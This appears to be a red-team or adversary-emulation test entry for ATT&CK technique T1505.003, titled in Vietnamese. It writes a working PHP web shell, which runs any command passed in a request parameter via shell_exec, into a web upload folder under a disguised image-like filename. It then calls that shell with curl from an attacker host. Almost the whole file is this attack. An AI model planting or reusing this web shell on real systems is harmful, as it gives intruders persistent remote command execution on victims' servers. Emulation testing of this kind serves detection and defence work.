# id: T1505.003-webshell
# attack: T1505.003
# tactic: persistence
# name: Thả webshell PHP vào thư mục upload (ghi bằng www-data) rồi gọi lệnh qua nó
# executor: victim-www
printf '%s\n' '<?php if(isset($_REQUEST["c"])){echo shell_exec($_REQUEST["c"]);} ?>' > /var/www/html/uploads/img_2041.php
@attacker: curl -s -o /dev/null "http://$TARGET/uploads/img_2041.php?c=id"
